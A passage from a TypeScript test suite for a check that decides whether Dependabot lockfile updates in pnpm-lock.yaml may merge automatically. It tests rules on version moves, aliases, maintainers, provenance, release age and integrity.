        'lint-staged@17.6.3': { listr2: '9.0.1', 'string-argv': '0.4.0' },
      }),
    );
    await assertMergesLine(
      'each update is a minor or patch version, or a step named beside it lets it through: "lint-staged" 17.6.2 → 17.6.3 (patch), "string-argv" 0.3.2 → 0.4.0 (major, consumer-move, under "lint-staged" 17.6.2 → 17.6.3 (patch))',
    );
  });

  test('merges a package that starts to depend on a version the lockfile holds, naming the step', async () => {
    lockOnly(
      snapped(['follow-redirects@1.15.11', 'debug@4.4.3', 'fast-uri@3.1.0'], {
        'follow-redirects@1.15.11': {},
      }),
      snapped(['follow-redirects@1.15.11', 'debug@4.4.3', 'fast-uri@3.1.9'], {
        'follow-redirects@1.15.11(debug@4.4.3)': { debug: '4.4.3' },
      }),
    );
    await assertMergesLine(
      'each update is a minor or patch version, or a step named beside it lets it through: "fast-uri" 3.1.0 → 3.1.9 (patch), "debug" 4.4.3 (held-version, under "follow-redirects@1.15.11", which stays)',
    );
  });

  test('leaves a package new to the lockfile to the person, as the check reads no registry', async () => {
    lockOnly(
      snapped(['astro@7.3.8'], { 'astro@7.3.8': {} }),
      snapped(['astro@7.4.5', 'tinyps@0.5.1'], {
        'astro@7.4.5': { tinyps: '0.5.1' },
        'tinyps@0.5.1': {},
      }),
    );
    await assertLeft(
      /"astro@7.4.5" starts to depend on "tinyps" 0.5.1 in "pnpm-lock.yaml", a new name the check holds no registry facts of/,
    );
  });

  const waits: [string, string, string, RegExp][] = [
    [
      'a package that stays and moves its dependency to a major the lockfile holds',
      snapped(['baz@1.0.0', 'foo@1.0.0', 'foo@2.0.0', 'bar@1.0.0'], {
        'baz@1.0.0': { foo: '1.0.0' },
      }),
      snapped(['baz@1.0.0', 'foo@1.0.0', 'foo@2.0.0', 'bar@1.0.1'], {
        'baz@1.0.0': { foo: '2.0.0' },
      }),
      /"foo" 1.0.0 → 2.0.0 is "version-update:semver-major"/,
    ],
    [
      'a package that moves its dependency down',
      snapped(['baz@1.0.0', 'foo@1.0.0', 'foo@1.1.0', 'bar@1.0.0'], {
        'baz@1.0.0': { foo: '1.1.0' },
      }),
      snapped(['baz@1.0.0', 'foo@1.0.0', 'foo@1.1.0', 'bar@1.0.1'], {
        'baz@1.0.0': { foo: '1.0.0' },
      }),
      /"foo" 1.1.0 → 1.0.0 moves down in the snapshot "baz@1.0.0"/,
    ],
    [
      'a package whose dependency turns into an alias',
      snapped(['baz@1.0.0', 'foo@1.0.0', 'evil@1.0.0'], { 'baz@1.0.0': { foo: '1.0.0' } }),
      snapped(['baz@1.0.1', 'foo@1.0.0', 'evil@1.0.0'], { 'baz@1.0.1': { foo: 'evil@1.0.0' } }),
      /"foo" 1.0.0 → evil@1.0.0 is no move between registry versions/,
    ],
    [
      'a lockfile whose one change is a package that starts to depend on a version it holds',
      snapped(['follow-redirects@1.15.11', 'debug@4.4.3'], { 'follow-redirects@1.15.11': {} }),
      snapped(['follow-redirects@1.15.11', 'debug@4.4.3'], {
        'follow-redirects@1.15.11(debug@4.4.3)': { debug: '4.4.3' },
      }),
      /"pnpm-lock.yaml" moves no version/,
    ],
  ];
  for (const [name, parent, head, reason] of waits) {
    test(`leaves ${name} to the person`, async () => {
      lockOnly(parent, head);
      await assertLeft(reason);
    });
  }
});

describe('verdictOf, the steps that let a dependency through', () => {
  // The moment the check judges at, and the length of a day.
  const NOW = Date.parse('2026-12-01T05:17:00Z');
  const DAY = 86_400_000;
  const PULL_REQUEST = {
    author: DEPENDABOT,
    sender: DEPENDABOT,
    base: 'main',
    head: HEAD,
    defaultBranch: 'main',
  };
  const COMMIT = { sha: HEAD, author: DEPENDABOT, verified: true, parents: [PARENT] };
  const LOCKFILE = [{ path: 'pnpm-lock.yaml', status: 'modified' }];

  // A security update's lockfile, judged with the registry's facts at NOW.
  const verdictOn = (parent: string, head: string, registry: RegistryFacts = {}, now = NOW) =>
    verdictOf(
      PULL_REQUEST,
      [COMMIT],
      LOCKFILE,
      [{ path: 'pnpm-lock.yaml', before: parent, after: head }],
      registry,
      now,
    );
  // Each update a step let through, as its name, step and consumer, of a verdict that merges.
  const allowedOn = async (...args: Parameters<typeof verdictOn>) => {
    const verdict = await verdictOn(...args);
    if (verdict.merge === false) return assert.fail(verdict.reason);
    return verdict.updates.flatMap(update =>
      'allowedBy' in update ? [[update.name, update.allowedBy, update.consumer]] : [],
    );
  };
  // The reason of a verdict that leaves the pull request to the person.
  const reasonOn = async (...args: Parameters<typeof verdictOn>) => {
    const verdict = await verdictOn(...args);
    if (verdict.merge) return assert.fail('it merges');
    return verdict.reason;
  };
  // What the registry serves of one name: its maintainers, and each version published the given
  // days before NOW, to the millisecond, with the integrity the lockfile records and its
  // provenance repository.
  const served = (
    name: string,
    maintainers: string[],
    versions: Record<string, [days: number, repository: string | null]>,
  ): RegistryFacts => ({
    [name]: {
      maintainers,
      versions: Object.fromEntries(
        Object.entries(versions).map(([version, [days, repository]]) => [
          version,
          {
            publishedAt: NOW - Math.round(days * DAY),
            integrity: packageOf(`${name}@${version}`).resolution.integrity,
            repository,
          },
        ]),
      ),
    },
  });

  describe('held-version: a dependency at a version the parent holds', () => {
    test('lets a package that moves a patch start to depend on a held version', async () => {
      const allowed = await allowedOn(
        snapped(['vitest@4.1.2', '@vitest/coverage-v8@4.1.2'], { 'vitest@4.1.2': {} }),
        snapped(['vitest@4.1.11', '@vitest/coverage-v8@4.1.2'], {
          'vitest@4.1.11(@vitest/coverage-v8@4.1.2)': { '@vitest/coverage-v8': '4.1.2' },
        }),
      );
      assert.deepEqual(allowed, [['@vitest/coverage-v8', 'held-version', 'vitest@4.1.11']]);
    });
  });

  describe('held-name: a dependency at a minor or patch of a package the parent holds', () => {
    const BINDING = '@rolldown/binding-wasm32-wasi';
    const parent = snapped(
      [`${BINDING}@1.0.0-rc.12`, '@emnapi/core@1.9.2', '@emnapi/runtime@1.9.2'],
      {
        [`${BINDING}@1.0.0-rc.12`]: {},
      },
    );

    test('lets a package start to depend on a minor of a held package', async () => {
      const allowed = await allowedOn(
        parent,
        snapped([`${BINDING}@1.1.8`, '@emnapi/core@1.11.1', '@emnapi/runtime@1.9.2'], {
          [`${BINDING}@1.1.8`]: { '@emnapi/core': '1.11.1' },
        }),
      );
      assert.deepEqual(allowed, [['@emnapi/core', 'held-name', `${BINDING}@1.1.8`]]);
    });

    test('lets the same package start to depend on a second one', async () => {
      const allowed = await allowedOn(
        parent,
        snapped([`${BINDING}@1.1.8`, '@emnapi/core@1.11.1', '@emnapi/runtime@1.11.1'], {
          [`${BINDING}@1.1.8`]: { '@emnapi/core': '1.11.1', '@emnapi/runtime': '1.11.1' },
        }),
      );
      assert.deepEqual(allowed, [
        ['@emnapi/core', 'held-name', `${BINDING}@1.1.8`],
        ['@emnapi/runtime', 'held-name', `${BINDING}@1.1.8`],
      ]);
    });

    test('leaves a dependency at a version below every held one to the person', async () => {
      const reason = await reasonOn(
        snapped(['axios@1.14.0', 'https-proxy-agent@7.0.6'], { 'axios@1.14.0': {} }),
        snapped(['axios@1.22.0', 'https-proxy-agent@7.0.6', 'https-proxy-agent@5.0.1'], {
          'axios@1.22.0': { 'https-proxy-agent': '5.0.1' },
        }),
      );
      assert.match(reason, /"https-proxy-agent@5.0.1" moves down in "pnpm-lock.yaml"/);
    });
  });

  describe('same-maintainers: a new name of its consumer maintainers and source', () => {
    const HUMANFS_BEFORE = snapped(['@humanfs/core@0.19.1', '@humanfs/node@0.16.7'], {
      '@humanfs/core@0.19.1': {},
      '@humanfs/node@0.16.7': { '@humanfs/core': '0.19.1' },
    });
    const HUMANFS_AFTER = snapped(
      ['@humanfs/core@0.19.2', '@humanfs/node@0.16.8', '@humanfs/types@0.15.0'],
      {
        '@humanfs/core@0.19.2': { '@humanfs/types': '0.15.0' },
        '@humanfs/node@0.16.8': { '@humanfs/core': '0.19.2', '@humanfs/types': '0.15.0' },
        '@humanfs/types@0.15.0': {},
      },
    );
    const HUMANFS = {
      ...served('@humanfs/core', ['humanfs-owner'], { '0.19.2': [3, null] }),
      ...served('@humanfs/node', ['humanfs-owner'], { '0.16.8': [3, null] }),
      ...served('@humanfs/types', ['humanfs-owner'], { '0.15.0': [3, null] }),
    };

    test('lets a new name without provenance through, of one maintainer of each consumer', async () => {
      const allowed = await allowedOn(HUMANFS_BEFORE, HUMANFS_AFTER, HUMANFS);
      assert.deepEqual(allowed, [
        ['@humanfs/types', 'same-maintainers', '@humanfs/core@0.19.2'],
        ['@humanfs/types', 'same-maintainers', '@humanfs/node@0.16.8'],
      ]);
    });

    // rolldown 1.2.15 → 1.3.1 starts to depend on its new binding, three days public.
    const ROLLDOWN = 'rolldown/rolldown';
    const BINDING = '@rolldown/binding-wasm32-wasi';
    const rolldown = (
      repository: string | null,
      owners = ['rolldown-a', 'rolldown-b'],
    ): [string, string, RegistryFacts] => [
      snapped(['rolldown@1.2.15'], { 'rolldown@1.2.15': {} }),
      snapped(['rolldown@1.3.1', `${BINDING}@1.3.1`], {
        'rolldown@1.3.1': { [BINDING]: '1.3.1' },
        [`${BINDING}@1.3.1`]: {},
      }),
      {
        ...served('rolldown', ['rolldown-a', 'rolldown-b', 'rolldown-c'], {
          '1.3.1': [3, repository],
        }),
        ...served(BINDING, owners, { '1.3.1': [3, ROLLDOWN] }),
      },
    ];

    test("lets a new name through whose provenance names its consumer's repository", async () => {
      const verdict = await verdictOn(...rolldown(ROLLDOWN));
      assert.equal(verdict.merge, true);
      assert.deepEqual(verdict.merge && verdict.updates.at(-1), {
        name: BINDING,
        to: '1.3.1',
        allowedBy: 'same-maintainers',
        consumer: 'rolldown@1.3.1',
        repository: ROLLDOWN,
      });
    });

    // Each refusal of the step, with what the facts show instead, in place of their whole set.
    const [ROLLDOWN_BEFORE, ROLLDOWN_AFTER, ROLLDOWN_FACTS] = rolldown(ROLLDOWN);
    const { rolldown: consumerFacts, ...bindingFacts } = ROLLDOWN_FACTS;
    const refused: [string, RegistryFacts, string][] = [
      [
        "another repository than the consumer's",
        rolldown('rolldown/rolldown-binding')[2],
        "a new name of its consumer's maintainers from another source repository, rolldown/rolldown",
      ],
      [
        'provenance where the consumer has none',
        rolldown(null)[2],
        "a new name with provenance where its consumer's version has none",
      ],
      [
        "a maintainer outside the consumer's",
        rolldown(ROLLDOWN, ['rolldown-a', 'someone-else'])[2],
        'a new name of other maintainers',
      ],
      ['no maintainer at all', rolldown(ROLLDOWN, [])[2], 'a new name of other maintainers'],
      [
        "a maintainer the consumer's lists in other letters",
        rolldown(ROLLDOWN, ['Rolldown-a'])[2],
        'a new name of other maintainers',
      ],
      [
        "the consumer's version missing from the facts",
        {
          ...bindingFacts,
          rolldown: { maintainers: consumerFacts?.maintainers ?? [], versions: {} },
        },
        "a new name with provenance whose consumer's version the check holds no registry facts of",
      ],
      [
        "the consumer's name missing from the facts",
        bindingFacts,
        'a new name whose consumer "rolldown@1.3.1" the check holds no registry facts of',
      ],
    ];
    for (const [name, registry, cause] of refused) {
      test(`leaves a new name with ${name} to the release age, which it is too young for`, async () => {
        assert.equal(
          await reasonOn(ROLLDOWN_BEFORE, ROLLDOWN_AFTER, registry),
          `"rolldown@1.3.1" starts to depend on "@rolldown/binding-wasm32-wasi" 1.3.1 in "pnpm-lock.yaml", ${cause}, public for 3 days; it merges from 14 days on, with a later pull request`,
        );
      });
    }

    test('leaves a new name whose version the registry does not serve to the person', async () => {
      const { '@humanfs/types': types, ...rest } = HUMANFS;
      const registry = {
        ...rest,
        '@humanfs/types': { maintainers: types?.maintainers ?? [], versions: {} },
      };
      const reason = await reasonOn(HUMANFS_BEFORE, HUMANFS_AFTER, registry);
      assert.match(
        reason,
        /"@humanfs\/types" 0.15.0 in "pnpm-lock.yaml", a new name whose version the registry does not serve/,
      );
    });
  });

  describe('alias: a dependency as an alias of a version the parent holds', () => {
    const JSDOC_BEFORE = snapped(['eslint-plugin-jsdoc@64.3.10', '@typescript/typescript6@6.0.2'], {
      'eslint-plugin-jsdoc@64.3.10': {},
    });

    test('lets a package start to depend on an alias of a held version', async () => {
      const allowed = await allowedOn(
        JSDOC_BEFORE,
        snapped(['eslint-plugin-jsdoc@64.5.4', '@typescript/typescript6@6.0.2'], {
          'eslint-plugin-jsdoc@64.5.4': { typescript: '@typescript/typescript6@6.0.2' },
        }),
      );
      assert.deepEqual(allowed, [['typescript', 'alias', 'eslint-plugin-jsdoc@64.5.4']]);
    });

    test('lets another package start to depend on an alias of a held version', async () => {
      const allowed = await allowedOn(
        snapped(['@typescript-eslint/typescript-estree@8.70.0', 'typescript@7.0.2'], {
          '@typescript-eslint/typescript-estree@8.70.0': {},
        }),
        snapped(['@typescript-eslint/typescript-estree@8.74.0', 'typescript@7.0.2'], {
          '@typescript-eslint/typescript-estree@8.74.0': {
            '@typescript/native': 'typescript@7.0.2',
          },
        }),
      );
      assert.deepEqual(allowed, [
        ['@typescript/native', 'alias', '@typescript-eslint/typescript-estree@8.74.0'],
      ]);
    });

    test('leaves an alias of a version the parent does not hold to the person', async () => {
      const reason = await reasonOn(
        JSDOC_BEFORE,
        snapped(['eslint-plugin-jsdoc@64.5.4', '@typescript/typescript6@6.0.3'], {
          'eslint-plugin-jsdoc@64.5.4': { typescript: '@typescript/typescript6@6.0.3' },
        }),
      );
      assert.match(
        reason,
        /^"eslint-plugin-jsdoc@64.5.4" starts to depend on "typescript" @typescript\/typescript6@6.0.3 in "pnpm-lock.yaml"$/,
      );
    });
  });

  describe('consumer-move: a move outside ^from under a consumer that moves', () => {
    const moved: [string, string, string, string, string, string][] = [
      ['a major', 'eslint', '10.14.0', '10.15.0', 'minimatch', '10.2.6 11.0.9'],
      [
        'a prerelease',
        'wrangler',
        '4.171.0',
        '4.171.1',
        'miniflare',
        '5.20261201.0-beta 5.20261203.0-beta',
      ],
      ['a 0.x minor', 'rolldown', '1.2.15', '1.2.16', '@oxc-project/types', '0.155.0 0.156.0'],
    ];
    for (const [kind, consumer, from, to, name, versions] of moved) {
      test(`lets ${kind} of a dependency through under a package that moves a minor or patch`, async () => {
        const [old, next] = versions.split(' ');
        const allowed = await allowedOn(
          snapped([`${consumer}@${from}`, `${name}@${old}`], {
            [`${consumer}@${from}`]: { [name]: old ?? '' },
          }),
          snapped([`${consumer}@${to}`, `${name}@${next}`], {
            [`${consumer}@${to}`]: { [name]: next ?? '' },
          }),
        );
        assert.deepEqual(allowed, [[name, 'consumer-move', `${consumer}@${to}`]]);
      });
    }

    // a 1.0.0 → 1.0.1 moves d to 2.0.0; of the two parent snapshots of a@1.0.0, one had d 1.0.0, a
    // major below, and the other a second value, in either order of the parent's keys.
    const paired = (first: string, second: string) =>
      snapped(['a@1.0.0', 'd@1.0.0', 'd@3.0.0', 'p@1.0.0', 'p@2.0.0', 'x@3.0.0'], {
        [`a@1.0.0(p@${first === '1.0.0' ? '1.0.0' : '2.0.0'})`]: { d: first },
        [`a@1.0.0(p@${second === '1.0.0' ? '1.0.0' : '2.0.0'})`]: { d: second },
      });
    const PAIRED_AFTER = snapped(['a@1.0.1', 'd@1.0.0', 'd@2.0.0', 'd@3.0.0', 'x@3.0.0'], {
      'a@1.0.1(p@1.0.0)': { d: '2.0.0' },
    });
    const disagreeing: [string, string, string, string][] = [
      ['a major, then a move down', '1.0.0', '3.0.0', '"d" 3.0.0 → 2.0.0 moves down'],
      ['a move down, then a major', '3.0.0', '1.0.0', '"d" 3.0.0 → 2.0.0 moves down'],
      [
        'a major, then an alias',
        '1.0.0',
        'x@3.0.0',
        '"d" x@3.0.0 → 2.0.0 is no move between registry versions',
      ],
    ];
    for (const [name, first, second, refusal] of disagreeing) {
      test(`leaves a dependency whose paired snapshots give ${name} to the person`, async () => {
        assert.equal(
          await reasonOn(paired(first, second), PAIRED_AFTER),
          `${refusal} in the snapshot "a@1.0.1(p@1.0.0)" of "pnpm-lock.yaml"`,
        );
      });
    }

    test('leaves a dependency that moves a major under a package that stays to the person', async () => {
      const reason = await reasonOn(
        snapped(['jest-mock@30.3.0', '@types/node@20.19.9', 'fast-uri@3.1.0'], {
          'jest-mock@30.3.0': { '@types/node': '20.19.9' },
        }),
        snapped(['jest-mock@30.3.0', '@types/node@26.6.5', 'fast-uri@3.1.9'], {
          'jest-mock@30.3.0': { '@types/node': '26.6.5' },
        }),
      );
      assert.match(
        reason,
        /^"@types\/node" 20.19.9 → 26.6.5 is "version-update:semver-major" in the snapshot "jest-mock@30.3.0" of "pnpm-lock.yaml", and "jest-mock@30.3.0" stays$/,
      );
    });

    test('leaves a direct 0.x minor to the person, as an importer is never its consumer', async () => {
      const direct = (version: string) =>
        lockDocument([`three@${version}`], {
          '.': { dependencies: { three: locked(`^${version}`, version) } },
        });
      const reason = await reasonOn(direct('0.128.0'), direct('0.187.0'));
      assert.match(
        reason,
        /^"three" 0.128.0 → 0.187.0 is "version-update:semver-major", and only minor and patch versions merge$/,
      );
    });
  });

  describe('release-age: a new name of other maintainers, 14 days public', () => {
    const ASTRO = 'withastro/astro';
    const TINYPS = 'tinylibs/tinyps';
    const astro = (version: string): [string, string] => [
      snapped(['astro@7.3.8'], { 'astro@7.3.8': {} }),
      snapped([`astro@${version}`, 'tinyps@0.5.1'], {
        [`astro@${version}`]: { tinyps: '0.5.1' },
        'tinyps@0.5.1': {},
      }),
    ];
    const registry = (version: string, days: number) => ({
      ...served('astro', ['astro-a', 'astro-b'], { [version]: [1, ASTRO] }),
      ...served('tinyps', ['tinylibs-a'], { '0.5.1': [days, TINYPS] }),
    });

    test('lets a new name through 18 days after the registry published its version', async () => {
      const verdict = await verdictOn(...astro('7.4.5'), registry('7.4.5', 18.1));
      assert.equal(verdict.merge, true);
      assert.deepEqual(verdict.merge && verdict.updates.at(-1), {
        name: 'tinyps',
        to: '0.5.1',
        allowedBy: 'release-age',
        consumer: 'astro@7.4.5',
        releaseAge: 26_064,
      });
    });

    test('lets a new name through exactly 14 days after its version was published', async () => {
      const allowed = await allowedOn(...astro('7.4.5'), registry('7.4.5', 14));
      assert.deepEqual(allowed, [['tinyps', 'release-age', 'astro@7.4.5']]);
    });

    test('lets a new name of a maintainer outside its consumer through at 15 days', async () => {
      const allowed = await allowedOn(
        snapped(['@astrojs/markdown-satteri@0.4.9', 'satteri@0.10.5'], {
          '@astrojs/markdown-satteri@0.4.9': { satteri: '0.10.5' },
          'satteri@0.10.5': {},
        }),
        snapped(
          [
            '@astrojs/markdown-satteri@0.4.10',
            'satteri@0.11.7',
            '@bruits/satteri-android-arm64@0.11.7',
          ],
          {
            '@astrojs/markdown-satteri@0.4.10': { satteri: '0.11.7' },
            'satteri@0.11.7': { '@bruits/satteri-android-arm64': '0.11.7' },
            '@bruits/satteri-android-arm64@0.11.7': {},
          },
        ),
        {
          ...served('satteri', ['bruits-a'], {
            '0.11.7': [15.3, 'bruits/satteri'],
          }),
          ...served('@bruits/satteri-android-arm64', ['bruits-a', 'bruits-b'], {
            '0.11.7': [15.3, 'bruits/satteri'],
          }),
        },
      );
      assert.deepEqual(allowed, [
        ['satteri', 'consumer-move', '@astrojs/markdown-satteri@0.4.10'],
        ['@bruits/satteri-android-arm64', 'release-age', 'satteri@0.11.7'],
      ]);
    });

    // Only a clock and a publish time that are both numbers, 14 days apart or more, let it through.
    const unpublished = registry('7.4.4', 30);
    const tinyps = unpublished['tinyps']?.versions['0.5.1'];
    if (tinyps !== undefined) tinyps.publishedAt = Number.NaN;
    const young: [string, RegistryFacts, number, string][] = [
      [
        'public for 11 days',
        registry('7.4.4', 11.1),
        NOW,
        'public for 11 days; it merges from 14 days on, with a later pull request',
      ],
      [
        'public for 14 days less 1 ms',
        registry('7.4.4', 14 - 1 / DAY),
        NOW,
        'public for 13 days; it merges from 14 days on, with a later pull request',
      ],
      [
        'published after the clock',
        registry('7.4.4', -1),
        NOW,
        "published after the check's clock",
      ],
      [
        'judged by a clock that is no number',
        registry('7.4.4', 30),
        Number.NaN,
        "and its publish time or the check's clock is no number",
      ],
      [
        'with a publish time that is no number',
        unpublished,
        NOW,
        "and its publish time or the check's clock is no number",
      ],
    ];
    for (const [name, facts, now, age] of young) {
      test(`leaves a new name ${name} to the person`, async () => {
        assert.equal(
          await reasonOn(...astro('7.4.4'), facts, now),
          `"astro@7.4.4" starts to depend on "tinyps" 0.5.1 in "pnpm-lock.yaml", a new name of other maintainers, ${age}`,
        );
      });
    }

    test('leaves a new name the registry serves with another integrity to the person', async () => {
      const facts = registry('7.4.5', 30);
      const tinyps = facts['tinyps']?.versions['0.5.1'];
      assert.ok(tinyps);
      tinyps.integrity = packageOf('tinyps@0.5.1', 'republished').resolution.integrity;
      assert.match(
        await reasonOn(...astro('7.4.5'), facts),
        /a new name the registry serves with another integrity than the lockfile's$/,
      );
    });

    test('leaves a new name under a package an importer moves by a 0.0.x to the person, by that move', async () => {
      const runtime = '@anthropic-ai/sandbox-runtime';
      const lock = (
        version: string,
        packages: string[],
        snapshots: Record<string, Record<string, string>>,
      ) =>
        snapped([`${runtime}@${version}`, ...packages], snapshots, {
          '.': { dependencies: { [runtime]: locked(version, version) } },
        });
      const reason = await reasonOn(
        lock('0.0.81', [], { [`${runtime}@0.0.81`]: {} }),
        lock('0.0.82', ['@microsoft/mxc-sdk@1.0.1'], {
          [`${runtime}@0.0.82`]: { '@microsoft/mxc-sdk': '1.0.1' },
          '@microsoft/mxc-sdk@1.0.1': {},
        }),
        served('@microsoft/mxc-sdk', ['microsoft-a'], { '1.0.1': [200, null] }),
      );
      assert.equal(
        reason,
        '"@anthropic-ai/sandbox-runtime" 0.0.81 → 0.0.82 is "version-update:semver-major", and only minor and patch versions merge',
      );
    });
  });

  describe('the versions the steps let through decide what reaches them', () => {
    test('lets a major through that each package reaching it carries, and a new name under it', async () => {
      // eslint and two packages beside it move minimatch 10.2.6 → 11.0.9, which starts to depend
      // on a new name.
      const GLOB = '@isaacs/nonrecursive-glob-match';
      const before = snapped(
        [
          'eslint@10.14.0',
          '@eslint/config-array@0.23.5',
          '@typescript-eslint/typescript-estree@8.72.2',
          'minimatch@10.2.6',
        ],
        {
          'eslint@10.14.0': { '@eslint/config-array': '0.23.5', minimatch: '10.2.6' },
          '@eslint/config-array@0.23.5': { minimatch: '10.2.6' },
          '@typescript-eslint/typescript-estree@8.72.2': { minimatch: '10.2.6' },
          'minimatch@10.2.6': {},
        },
      );
      const after = snapped(
        [
          'eslint@10.15.0',
          '@eslint/config-array@0.23.6',
          '@typescript-eslint/typescript-estree@8.74.0',
          'minimatch@11.0.9',
          `${GLOB}@1.1.0`,
        ],
        {
          'eslint@10.15.0': { '@eslint/config-array': '0.23.6', minimatch: '11.0.9' },
          '@eslint/config-array@0.23.6': { minimatch: '11.0.9' },
          '@typescript-eslint/typescript-estree@8.74.0': { minimatch: '11.0.9' },
          'minimatch@11.0.9': { [GLOB]: '1.1.0' },
          [`${GLOB}@1.1.0`]: {},
        },
      );
      const allowed = await allowedOn(before, after, {
        ...served('minimatch', ['glob-owner'], {
          '11.0.9': [20, 'isaacs/minimatch'],
        }),
        ...served(GLOB, ['glob-owner'], { '1.1.0': [5, null] }),
      });
      assert.deepEqual(allowed, [
        ['minimatch', 'consumer-move', 'eslint@10.15.0'],
        [GLOB, 'same-maintainers', 'minimatch@11.0.9'],
        ['minimatch', 'consumer-move', '@eslint/config-array@0.23.6'],
        ['minimatch', 'consumer-move', '@typescript-eslint/typescript-estree@8.74.0'],
      ]);
    });

    test('lets new names through under a major a package carries', async () => {
      const allowed = await allowedOn(
        snapped(['astro@7.3.8', 'unifont@0.7.5'], {
          'astro@7.3.8': { unifont: '0.7.5' },
          'unifont@0.7.5': {},
        }),
        snapped(['astro@7.4.5', 'unifont@1.0.3', 'fnv1a-64@0.1.2', 'std-env@4.3.0'], {
          'astro@7.4.5': { unifont: '1.0.3' },
          'unifont@1.0.3': { 'fnv1a-64': '0.1.2', 'std-env': '4.3.0' },
          'fnv1a-64@0.1.2': {},
          'std-env@4.3.0': {},
        }),
        {
          ...served('unifont', ['unjs-a', 'fnv-a'], {
            '1.0.3': [10, 'unjs/unifont'],
          }),
          ...served('fnv1a-64', ['fnv-a'], {
            '0.1.2': [90, 'danielroe/fnv1a-64'],
          }),
          ...served('std-env', ['unjs-b'], { '4.3.0': [63, null] }),
        },
      );
      assert.deepEqual(allowed, [
        ['unifont', 'consumer-move', 'astro@7.4.5'],
        ['fnv1a-64', 'release-age', 'unifont@1.0.3'],
        ['std-env', 'release-age', 'unifont@1.0.3'],
      ]);
    });

    test('leaves a direct major to the person by its own move, though a major moves under it', async () => {
      const lock = (node: string, undici: string) =>
        snapped(
          [`@types/node@${node}`, `undici-types@${undici}`],
          { [`@types/node@${node}`]: { 'undici-types': undici }, [`undici-types@${undici}`]: {} },
          { '.': { devDependencies: { '@types/node': locked(node, node) } } },
        );
      assert.equal(
        await reasonOn(lock('24.19.2', '7.24.6'), lock('26.6.11', '8.9.0')),
        '"@types/node" 24.19.2 → 26.6.11 is "version-update:semver-major", and only minor and patch versions merge',
      );
    });

    test('names a version once with the dependency that let it through, down a chain of majors', async () => {
      const allowed = await allowedOn(
        snapped(['a@1.0.0', 'm@1.0.0', 'q@1.0.0', 'r@1.0.0'], {
          'a@1.0.0': { m: '1.0.0' },
          'm@1.0.0': { q: '1.0.0' },
          'q@1.0.0': {},
          'r@1.0.0': {},
        }),
        snapped(['a@1.0.1', 'm@2.0.0', 'q@3.0.0', 'r@5.0.0'], {
          'a@1.0.1': { m: '2.0.0' },
          'm@2.0.0': { q: '3.0.0', r: '5.0.0' },
          'q@3.0.0': {},
          'r@5.0.0': {},
        }),
      );
      assert.deepEqual(allowed, [
        ['m', 'consumer-move', 'a@1.0.1'],
        ['q', 'consumer-move', 'm@2.0.0'],
        ['r', 'consumer-move', 'm@2.0.0'],
      ]);
    });

    test('lets nothing through in a cycle of new names no accepted package reaches', async () => {
      const facts = {
        ...served('cycle-a', ['owner'], { '1.0.0': [30, null] }),
        ...served('cycle-b', ['owner'], { '1.0.0': [30, null] }),
      };
      const reason = await reasonOn(
        snapped(['fast-uri@3.1.0'], {}),
        snapped(['fast-uri@3.1.9', 'cycle-a@1.0.0', 'cycle-b@1.0.0'], {
          'cycle-a@1.0.0': { 'cycle-b': '1.0.0' },
          'cycle-b@1.0.0': { 'cycle-a': '1.0.0' },
        }),
        facts,
      );
      assert.match(
        reason,
        /^"cycle-a@1.0.0" starts to depend on "cycle-b" 1.0.0 in "pnpm-lock.yaml", and no step lets "cycle-a@1.0.0" through$/,
      );
    });
  });

  describe('the two passes', () => {
    const BEFORE = snapped(
      ['astro@7.3.8', 'three@0.128.0'],
      { 'astro@7.3.8': {} },
      {
        '.': { dependencies: { three: locked('0.128.0', '0.128.0') } },
      },
    );
    const after = (three: string) =>
      snapped(
        ['astro@7.4.5', `three@${three}`, 'tinyps@0.5.1', 'verkit@0.4.1'],
        {
          'astro@7.4.5': { tinyps: '0.5.1', verkit: '0.4.1' },
          'tinyps@0.5.1': {},
          'verkit@0.4.1': {},
        },
        { '.': { dependencies: { three: locked(three, three) } } },
      );
    const changes = (three: string) => [
      { path: 'pnpm-lock.yaml', before: BEFORE, after: after(three) },
    ];

    test('names each new name and its consumer to read, in the order of the lockfile', async () => {
      const reads = await registryReadsOf(PULL_REQUEST, [COMMIT], LOCKFILE, changes('0.128.0'));
      assert.deepEqual(reads, [
        { name: 'tinyps', version: '0.5.1' },
        { name: 'astro', version: '7.4.5' },
        { name: 'verkit', version: '0.4.1' },
      ]);
    });

    test('names nothing to read for a pull request the first pass leaves to the person', async () => {
      const reads = await registryReadsOf(PULL_REQUEST, [COMMIT], LOCKFILE, changes('0.187.0'));
      assert.deepEqual(reads, []);
    });

    test("keeps the first pass's reason, though the registry refuses a new name before it", async () => {
      const direct = (version: string) =>
        lockDocument([`three@${version}`], {
          '.': { dependencies: { three: locked(version, version) } },
        });
      const verdict = await verdictOf(
        PULL_REQUEST,
        [COMMIT],
        [...LOCKFILE, { path: 'tools/pnpm-lock.yaml', status: 'modified' }],
        [
          ...changes('0.128.0'),
          { path: 'tools/pnpm-lock.yaml', before: direct('0.128.0'), after: direct('0.187.0') },
        ],
        {
          ...served('astro', ['astro-a'], { '7.4.5': [1, null] }),
          ...served('tinyps', ['tinylibs-a'], { '0.5.1': [1, null] }),
          ...served('verkit', ['verkit-a'], { '0.4.1': [1, null] }),
        },
        NOW,
      );
      assert.deepEqual(verdict, {
        merge: false,
        reason:
          '"three" 0.128.0 → 0.187.0 is "version-update:semver-major", and only minor and patch versions merge',
      });
    });
  });

  describe('a document whose dependency names a version its packages lack', () => {
    // pnpm writes a key in packages for each registry version a dependency resolves to; the rule
    // tells held, new and a move by packages, so a document without one waits as it is.
    const lacking: [string, string, string, string][] = [
      [
        "a parent's snapshot, under a dependency that then moves a patch",
        snapped(['bar@1.0.0'], { 'bar@1.0.0': { foo: '1.0.0' } }),
        snapped(['bar@1.0.1', 'foo@1.0.1'], { 'bar@1.0.1': { foo: '1.0.1' }, 'foo@1.0.1': {} }),
        'the snapshot "bar@1.0.0" of "pnpm-lock.yaml" at the parent depends on "foo@1.0.0", which its packages lack',
      ],
      [
        "a parent's snapshot, under a dependency that then moves a major",
        snapped(['bar@1.0.0'], { 'bar@1.0.0': { foo: '1.0.0' } }),
        snapped(['bar@1.0.1', 'foo@2.0.0'], { 'bar@1.0.1': { foo: '2.0.0' }, 'foo@2.0.0': {} }),
        'the snapshot "bar@1.0.0" of "pnpm-lock.yaml" at the parent depends on "foo@1.0.0", which its packages lack',
      ],
      [
        "the commit's snapshot",
        snapped(['bar@1.0.0', 'foo@1.0.0'], { 'bar@1.0.0': { foo: '1.0.0' }, 'foo@1.0.0': {} }),
